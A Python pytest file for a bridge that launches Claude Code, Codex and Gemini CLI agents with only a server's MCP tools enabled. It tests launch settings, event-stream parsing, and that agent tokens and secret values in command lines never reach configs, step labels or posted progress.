    config = (the_task.configdir / "codex-home" / "config.toml").read_text()
    assert (
        'bearer_token_env_var = "COSMOS_AGENT_TOKEN"\nhttp_headers = { "X-Cosmos-Mention" = "7" }\n' in config
    )
    launch = Gemini(["gemini"]).launch(the_task)
    gemini = json.loads(Path(launch.env["GEMINI_CLI_SYSTEM_SETTINGS_PATH"]).read_text())
    assert gemini["mcpServers"]["cosmos"]["headers"]["X-Cosmos-Mention"] == "7"
    assert the_task.token not in json.dumps([claude, gemini]) + config


def test_claude_stream_becomes_steps_and_usage(tmp_path: Path):
    the_task, steps = stepping(tmp_path)
    runner = Claude(["claude"])
    progress = replay(runner, the_task, "claude.jsonl")
    assert [line for line in progress if line] == ["Calling WebFetch"]  # not cosmos's: a note
    assert list(steps.values()) == [
        {
            "key": "call-1",
            "kind": "think",
            "label": "Model call",
            "status": "done",
            "input_tokens": 13051,
            "output_tokens": 80,
        },
        {
            "key": "call-2",
            "kind": "think",
            "label": "Model call",
            "status": "done",
            "input_tokens": 13353,
            "output_tokens": 20,
        },
        {
            "key": "call-3",
            "kind": "think",
            "label": "Model call",
            "status": "done",
            "input_tokens": 13404,
            "output_tokens": 40,
        },
    ]
    assert runner.usage == {"input_tokens": 39808, "output_tokens": 140}
    assert runner.answer("", the_task) == "The run is clean." and runner.model == "claude-sonnet-4-5"


def test_codex_stream_becomes_steps(tmp_path: Path):
    the_task, steps = stepping(tmp_path)
    runner = Codex(["codex"])
    runner.last = tmp_path / "none.txt"
    assert all(line is None for line in replay(runner, the_task, "codex.jsonl"))
    assert list(steps.values()) == [
        {"key": "tool-item_2", "kind": "tool", "label": "rg", "status": "failed"},  # never its arguments
        {"key": "tool-item_3", "kind": "tool", "label": "search_issues", "status": "done"},
        {
            "key": "turn-1",
            "kind": "think",
            "label": "Model call",
            "status": "done",
            "input_tokens": 24763,
            "output_tokens": 122,
        },
        {
            "key": "turn-2",
            "kind": "think",
            "label": "Model call",
            "status": "done",
            "input_tokens": 25120,
            "output_tokens": 38,
        },
    ]
    assert runner.usage is None  # the server sums the steps' tokens
    assert runner.answer("", the_task) == "The run is clean."


@pytest.mark.parametrize(
    ("command", "name"),
    [
        ("bash -lc 'PGPASSWORD=hunter2 psql -c \"select 1\"'", "psql"),
        ("TOKEN=abc123 DEBUG=1 /usr/bin/curl -s https://example.org", "curl"),
        (["bash", "-lc", "rg -n error logs/"], "rg"),
        ("bash -lc 'PGPASSWORD=hunter2'", "command"),
    ],
)
def test_a_codex_command_step_shows_the_program_only(command: Any, name: str):
    """A value the command sets before its program (`KEY=value program`) is input, like its arguments."""
    assert Codex.tool_name({"type": "command_execution", "command": command}) == name


def test_an_acp_execute_step_shows_the_program_only(tmp_path: Path):
    """An ACP tool call of kind `execute` may carry a whole command line as its title: its step shows the
    program only, as a Codex command step does; other kinds keep their title."""
    the_task, found = stepping(tmp_path)
    runner = AcpRunner(["agent"])
    runner.task = the_task
    for update in (
        {"toolCallId": "c1", "kind": "execute", "title": "bash -lc 'TOKEN=abc123 curl -s https://x.org'"},
        {"toolCallId": "c2", "kind": "execute", "title": "`PGPASSWORD=hunter2 psql -c 'select 1'`"},
        {"toolCallId": "c3", "kind": "search", "title": "grep -n error logs/"},
    ):
        runner.on_notify("session/update", {"update": {"sessionUpdate": "tool_call", **update}})
    runner.on_notify(
        "session/update",
        {
            "update": {
                "sessionUpdate": "tool_call_update",
                "toolCallId": "c1",
                "title": "DEBUG=1 /usr/bin/rg --secret abc",
                "status": "completed",
            }
        },
    )
    assert {key: (s["label"], s["status"]) for key, s in found.items()} == {
        "tool-c1": ("rg", "done"),
        "tool-c2": ("psql", "running"),
        "tool-c3": ("grep -n error logs/", "running"),
    }


@pytest.mark.parametrize(
    ("command", "name"),
    [
        ("PGPASSWORD='correct horse battery…", "command"),
        ("bash -lc \"TOKEN='correct horse' psql -c 'select", "bash"),
        ("curl -s -H 'Authorization: Bearer abc def", "curl"),
        ("bash -lc 'PGPASSWORD=\"correct horse battery", "bash"),
        ("PGPASSWORD=correct\\ horse psql -c select\\", "command"),
    ],
)
def test_a_command_cut_inside_a_quote_shows_no_word_of_a_value(tmp_path: Path, command: str, name: str):
    """An agent may cut a long command line (an ACP title, most often). When the cut leaves a quote or an
    escape open, the step shows the program only if it stands before the first of them, and never a word
    from inside a value (a value may hold spaces)."""
    assert bridge_mod.program(command) == name
    the_task, found = stepping(tmp_path)
    runner = AcpRunner(["agent"])
    runner.task = the_task
    update = {"sessionUpdate": "tool_call", "toolCallId": "c1", "kind": "execute", "title": command}
    runner.on_notify("session/update", {"update": update})
    assert [s["label"] for s in found.values()] == [name]


def test_gemini_stream_becomes_steps_and_usage(tmp_path: Path):
    the_task, steps = stepping(tmp_path)
    runner = Gemini(["gemini"])
    assert all(line is None for line in replay(runner, the_task, "gemini.jsonl"))
    assert list(steps.values()) == [
        {
            "key": "tool-google_web_search-1762941603000-3c4d",
            "kind": "tool",
            "label": "google_web_search",
            "status": "failed",
        },
    ]
    assert runner.usage == {"input_tokens": 14800, "output_tokens": 240}
    assert runner.answer("", the_task) == "The run is clean."


def test_streams_against_an_old_server_are_progress_lines(tmp_path: Path):
    the_task = task(tmp_path)
    assert [line for line in replay(Claude(["claude"]), the_task, "claude.jsonl") if line] == [
        "Calling get_run",
        "Calling WebFetch",
    ]
    codex = [line for line in replay(Codex(["codex"]), the_task, "codex.jsonl") if line]
    assert codex == ["Calling get_run", "Calling search_issues"]
    gemini = [line for line in replay(Gemini(["gemini"]), the_task, "gemini.jsonl") if line]
    assert gemini == ["Calling get_run", "Calling google_web_search"]


def test_claude_launcher(tmp_path: Path):
    the_task = task(tmp_path)
    launch = Claude(["claude"]).launch(the_task)
    config = the_task.configdir / "cosmos-mcp.json"
    assert launch.argv == [
        "claude",
        "-p",
        "You are @x. Answer the comment.",
        "--mcp-config",
        str(config),
        "--strict-mcp-config",
        "--tools",
        "",  # no built-in tools: no Read, Grep, Bash or WebFetch on the owner's machine
        "--setting-sources",
        "",  # nor the allow rules of the owner's own settings files
        "--allowedTools",
        "mcp__cosmos__*",
        "--permission-mode",
        "dontAsk",
        "--output-format",
        "stream-json",
        "--verbose",
    ]
    assert json.loads(config.read_text()) == {
        "mcpServers": {
            "cosmos": {
                "type": "http",
                "url": "https://cosmos.example.org/mcp",
                "headers": {"Authorization": "Bearer ${COSMOS_AGENT_TOKEN}"},
            }
        }
    }
    assert the_task.token not in " ".join(launch.argv) + config.read_text()
    runner = Claude(["claude"])
    events = [
        {"type": "system", "subtype": "init", "model": "claude-opus-test"},
        {"type": "assistant", "message": {"content": [{"type": "tool_use", "name": "mcp__cosmos__get_run"}]}},
        {"type": "assistant", "message": {"content": [{"type": "text", "text": "Draft"}]}},
        {"type": "result", "subtype": "success", "is_error": False, "result": "Final answer"},
    ]
    progress = [runner.on_line(json.dumps(e)) for e in events]
    assert progress == [None, "Calling get_run", None, None]
    assert runner.model == "claude-opus-test" and runner.answer("", the_task) == "Final answer"
    failing = Claude(["claude"])
    failing.on_line(json.dumps({"type": "result", "is_error": True, "result": "Credit balance is too low"}))
    with pytest.raises(RunFailed, match="Credit balance is too low"):
        failing.answer("", the_task)


def test_codex_launcher(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    own = tmp_path / "own-codex"
    own.mkdir()
    (own / "auth.json").write_text("{}")
    monkeypatch.setenv("CODEX_HOME", str(own))
    the_task = task(tmp_path)
    runner = Codex(["codex"])
    launch = runner.launch(the_task)
    home = the_task.configdir / "codex-home"
    last = the_task.configdir / "codex-last-message.txt"
    assert launch.argv == [
        "codex",
        "exec",
        "--json",
        "--strict-config",
        "--skip-git-repo-check",
        "--sandbox",
        "read-only",
        "--output-last-message",
        str(last),
        "You are @x. Answer the comment.",
    ]
    assert launch.env == {"CODEX_HOME": str(home)}
    config = (home / "config.toml").read_text()
    assert '[mcp_servers.cosmos]\nurl = "https://cosmos.example.org/mcp"\n' in config
    assert 'bearer_token_env_var = "COSMOS_AGENT_TOKEN"' in config and 'exclude = ["COSMOS_*"]' in config
    assert 'web_search = "disabled"' in config
    # the names Codex 0.174 uses (`codex features list`): an unknown one stops the run (--strict-config)
    assert tomllib.loads(config)["features"] == dict.fromkeys(CODEX_NO_TOOLS, False)
    assert {
        "shell_tool",
        "unified_exec",
        "view_image",
        "apps",
        "plugins",
        "browser_use",
        "computer_use",
    } <= set(CODEX_NO_TOOLS)
    assert (home / "auth.json").is_symlink() and (home / "auth.json").resolve() == (own / "auth.json")
    assert the_task.token not in config + " ".join(launch.argv)
    started = {
        "type": "item.started",
        "item": {"type": "mcp_tool_call", "server": "cosmos", "tool": "get_sample"},
    }
    message = {"type": "item.completed", "item": {"type": "agent_message", "text": "from events"}}
    assert runner.on_line(json.dumps(started)) == "Calling get_sample"
    assert runner.on_line(json.dumps(message)) is None
    assert runner.answer("", the_task) == "from events"  # no last-message file
    last.write_text("from the file\n")
    assert runner.answer("", the_task) == "from the file\n"


def test_gemini_launcher(tmp_path: Path):
    the_task = task(tmp_path)
    runner = Gemini(["gemini"])
    launch = runner.launch(the_task)
    path = the_task.configdir / "gemini-settings.json"
    assert launch.argv == [
        "gemini",
        "-p",
        "You are @x. Answer the comment.",
        "--output-format",
        "stream-json",
        "--allowed-mcp-server-names",
        "cosmos",
    ]
    assert launch.env == {"GEMINI_CLI_SYSTEM_SETTINGS_PATH": str(path), "GEMINI_CLI_TRUST_WORKSPACE": "true"}
    settings = json.loads(path.read_text())
    assert settings == {
        "mcpServers": {
            "cosmos": {
                "httpUrl": "https://cosmos.example.org/mcp",
                "headers": {"Authorization": "Bearer ${COSMOS_AGENT_TOKEN}"},
                "trust": True,
            }
        },
        "mcp": {"allowed": ["cosmos"]},
        # an allow-list: no built-in tool, whatever its name, only cosmos's MCP tools
        "tools": {"core": ["mcp_cosmos_*"], "exclude": list(GEMINI_NO_TOOLS), "discoveryCommand": ""},
        "coreTools": ["mcp_cosmos_*"],
        "excludeTools": list(GEMINI_NO_TOOLS),
        "toolDiscoveryCommand": "",
    }
    # the same settings as the workspace's: Gemini CLI 0.72 skips a system settings file not owned by root
    assert json.loads((the_task.workdir / ".gemini" / "settings.json").read_text()) == settings
    assert {"run_shell_command", "read_file", "read_many_files", "glob", "grep_search", "web_fetch"} <= set(
        GEMINI_NO_TOOLS
    )
    lines = [
        {"type": "init", "model": "gemini-2.5-pro"},
        {"type": "tool_use", "tool_name": "list_samples"},
        {"type": "message", "role": "assistant", "content": "Two ", "delta": True},
        {"type": "message", "role": "assistant", "content": "samples.", "delta": True},
        {"type": "result", "status": "success"},
    ]
    assert [runner.on_line(json.dumps(line)) for line in lines] == [
        None,
        "Calling list_samples",
        None,
        None,
        None,
    ]
    assert runner.model == "gemini-2.5-pro" and runner.answer("", the_task) == "Two samples."
    broken = Gemini(["gemini"])
    broken.on_line(json.dumps({"type": "error", "message": "quota exceeded"}))
    with pytest.raises(RunFailed, match="quota exceeded"):
        broken.answer("", the_task)
    assert Gemini(["gemini"]).answer("plain text answer", the_task) == "plain text answer"


FAKE_CLAUDE = """#!{python}
import json, os, sys
args = sys.argv[1:]
config = json.load(open(args[args.index("--mcp-config") + 1]))
record = {{"args": args, "config": config, "has_token": bool(os.environ.get("COSMOS_AGENT_TOKEN")),
          "cwd": os.getcwd(), "cwd_empty": os.listdir(".") == []}}
json.dump(record, open({record!r}, "w"))
usage = {{"input_tokens": 10, "cache_read_input_tokens": 90, "output_tokens": 5}}
for event in [
    {{"type": "system", "subtype": "init", "model": "claude-test"}},
    {{"type": "assistant", "message": {{"id": "msg_1", "usage": usage,
        "content": [{{"type": "tool_use", "name": "mcp__cosmos__get_run"}}]}}}},
    {{"type": "result", "is_error": False, "result": "Claude says hi",
      "usage": {{"input_tokens": 20, "cache_read_input_tokens": 180, "output_tokens": 30}}}},
]:
    print(json.dumps(event), flush=True)
"""


def test_a_fake_claude_cli_end_to_end(setup: Setup, tmp_path: Path):
    """The claude preset runs whatever `claude` it is given; this one prints Claude Code's events."""
    record = tmp_path / "claude-record.json"
    script = tmp_path / "bin" / "claude"
    script.parent.mkdir()
    script.write_text(FAKE_CLAUDE.format(python=sys.executable, record=str(record)))
    script.chmod(script.stat().st_mode | stat.S_IEXEC)
    token = setup.agent("claude-uli")
    mention_id = setup.ask("@claude-uli hello")
    factory = make_runner_factory([str(script)], acp=False, exec_=False, url="http://testserver")
    outcomes = setup.bridge(token, "claude-uli", factory, template="explain").run_once()
    assert [o.status for o in outcomes] == ["answered"]
    reply = setup.comments()[-1]
    assert reply["body"] == "Claude says hi" and reply["via"] == "Claude Code"
    assert reply["author"]["model_label"] == "Claude Code · claude-test"
    seen = json.loads(record.read_text())
    prompt_text = seen["args"][seen["args"].index("-p") + 1]
    assert token not in prompt_text and "# Explain" in prompt_text and "@vera mentioned you" in prompt_text
    assert seen["has_token"] and seen["cwd_empty"]
    assert seen["config"]["mcpServers"]["cosmos"]["url"] == "http://testserver/mcp"
    assert seen["config"]["mcpServers"]["cosmos"]["headers"]["X-Cosmos-Mention"] == str(mention_id)
    found = setup.steps(mention_id)
    assert [(s["kind"], s["label"]) for s in found["items"]] == [
        ("note", "Waking Claude Code"),
        ("think", "Model call"),
    ]
    assert (found["mention"]["input_tokens"], found["mention"]["output_tokens"]) == (200, 30)  # the result's


# --- wiring ---------------------------------------------------------------------------------


def test_runner_factory_refuses_what_it_cannot_run(tmp_path: Path):
    with pytest.raises(BridgeError, match="after --"):
        make_runner_factory([], acp=False, exec_=False, url="")
    with pytest.raises(BridgeError, match="do not go together"):
        make_runner_factory([sys.executable], acp=True, exec_=True, url="")
    with pytest.raises(BridgeError, match="command not found"):
        make_runner_factory(["no-such-agent-cli-xyz"], acp=False, exec_=False, url="")
    with pytest.raises(BridgeError, match="--acp for an Agent Client Protocol agent"):
        make_runner_factory([sys.executable], acp=False, exec_=False, url="")
    assert bridge_mod.preset(["/usr/local/bin/codex", "--x"]) == "codex"
    assert bridge_mod.preset(["gemini.cmd"]) == "gemini"
    assert bridge_mod.preset(["claude-code"]) is None


def test_connect_checks_the_handle_and_the_mcp_endpoint(setup: Setup, make_app):
    token = setup.agent("script")
    with pytest.raises(BridgeError, match="belongs to @script, not @other"):
        setup.bridge(token, "other", exec_runner("ok")).connect()
    off = make_app(setup.settings.model_copy(update={"mcp": False}))
    with TestClient(off, headers=bearer(token)) as client:
        claude = Bridge(client, lambda: Claude(["claude"]), handle="script", token=token, say=lambda s: None)
        with pytest.raises(BridgeError, match="MCP endpoint turned off"):
            claude.connect()
        exec_ = Bridge(client, exec_runner("ok"), handle="script", token=token, say=lambda s: None)
        assert exec_.connect()["mcp_url"] is None  # --exec needs no MCP
    revoked = Bridge(
        TestClient(setup.app, headers=bearer("cosa_aaaaaaaa_" + "b" * 32)),
        exec_runner("ok"),
        handle="script",
        token="x",
        say=lambda s: None,
    )
    with pytest.raises(BridgeError, match="refused the agent token"):
        revoked.connect()


def test_do_agent_run_once(setup: Setup, capsys: pytest.CaptureFixture[str]):
    token = setup.agent("script")
    setup.ask("@script hi")
    with TestClient(setup.app, headers=bearer(token)) as client:
        answered = cli.do_agent_run(
            "@script",
            [sys.executable, ANSWER, "ok"],
            url="http://testserver",
            token=token,
            acp=False,
            exec_=True,
            template=None,
            model_label="Script 1.0",
            timeout=30,
            max_per_hour=20,
            concurrency=1,
            once=True,
            client=client,
        )
    assert answered == 1
    out = capsys.readouterr().out
    assert "answered" in out and token not in out
    assert setup.comments()[-1]["author"]["model_label"] == "Script 1.0"


@pytest.mark.parametrize(
    ("args", "env", "message"),
    [
        (["--url", "http://x", "--", "claude"], {}, "no agent token"),
        (["--url", "http://x", "--token", "cos_abc", "--", "claude"], {}, "not an agent token"),
        (["--", "claude"], {"COSMOS_AGENT_TOKEN": "cosa_x"}, "no server URL"),
        (
            ["--url", "http://x", "--template", "nope", "--", "claude"],
            {"COSMOS_AGENT_TOKEN": "cosa_x"},
            "--template",
        ),
    ],
)
def test_agent_run_command_line(
    args: list[str], env: dict[str, str], message: str, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
):
    monkeypatch.delenv("COSMOS_AGENT_TOKEN", raising=False)
    monkeypatch.delenv("COSMOS_URL", raising=False)
    monkeypatch.setenv("COSMOS_CONFIG", str(tmp_path / "none.json"))
    result = CliRunner().invoke(cli.app, ["agent", "run", "--agent", "me", *args], env=env)
    assert result.exit_code == 1 and message in result.output


def test_throttle_sends_at_most_one_line_per_interval():
    sent: list[str] = []
    throttle = Throttle(sent.append, every=60)
    throttle.offer("one")
    throttle.offer("two")
    throttle.offer("three")
    assert sent == ["one"]
    throttle.every = 0
    throttle.tick()
    assert sent == ["one", "three"]
    throttle.tick()
    assert sent == ["one", "three"]


def test_listen_reads_the_event_stream():
    item = {
        "id": 7,
        "from": {"kind": "user", "login": "vera"},
        "thread": {"target_type": "run", "target_id": "r"},
    }
    stream = (
        "retry: 5000\n\n"
        f"id: 7\nevent: mention\ndata: {json.dumps(item)}\n\n"
        "event: heartbeat\ndata: {}\n\n"
        ": a comment line\n\n"
        'event: closed\ndata: {"detail": "the agent token was revoked or the agent disabled"}\n\n'
    )
    seen_headers: list[httpx.Headers] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen_headers.append(request.headers)
        return httpx.Response(200, text=stream, headers={"content-type": "text/event-stream"})

    client = httpx.Client(base_url="http://cosmos.test", transport=httpx.MockTransport(handler))
    submitted: list[dict[str, Any]] = []

    class Pool:
        def submit(self, fn: Any, value: dict[str, Any]) -> None:
            submitted.append(value)

    bridge = Bridge(
        client, exec_runner("ok"), handle="x", token="t", say=lambda s: None, stop=threading.Event()
    )
    bridge.last_id = 3
    with pytest.raises(BridgeError, match="revoked"):
        bridge.listen(Pool())  # type: ignore[arg-type]
    assert submitted == [item] and bridge.last_id == 7
    assert seen_headers[0]["last-event-id"] == "3"
    events = list(parse_events(iter(stream.splitlines())))
    assert [kind for kind, _, _ in events] == ["mention", "heartbeat", "closed"]


def test_progress_lines_reach_the_server_without_the_token(setup: Setup):
    """What the bridge posts for a mention carries no token, whatever the agent printed."""
    token = setup.agent("script")
    mention_id = setup.ask("@script x")
    setup.bridge(token, "script", exec_runner("ok")).run_once()
    items = setup.steps(mention_id)["items"]
    assert items and all(token not in step["label"] for step in items)
    old = setup.ask("@script y")
    old_server(setup.bridge(token, "script", exec_runner("ok"))).run_once()
    rows = setup.db.scalars(select(AgentProgress).where(AgentProgress.mention_id == old)).all()
    assert rows and all(token not in row.text for row in rows)
